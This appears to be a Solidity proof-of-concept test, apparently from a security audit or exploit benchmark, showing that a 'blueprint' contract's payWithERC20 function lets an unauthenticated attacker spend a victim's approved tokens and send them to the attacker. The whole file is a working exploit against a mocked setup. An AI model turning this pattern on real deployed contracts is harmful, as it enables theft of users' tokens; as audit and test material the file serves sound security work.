// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_442_L11_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin registers payment token and sets create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds wallet and approves protocol for the agent-creation fee (normal setup)
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 100e18);

        // Attack: unauthenticated attacker calls payWithERC20 directly,
        // spending victim's allowance to attacker's own address
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100e18, VICTIM, ATTACKER);

        // Harmful outcome: victim loses tokens, attacker gains
        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not gain");
        assertEq(mockToken.balanceOf(VICTIM), 900e18, "victim did not lose");
    }
}
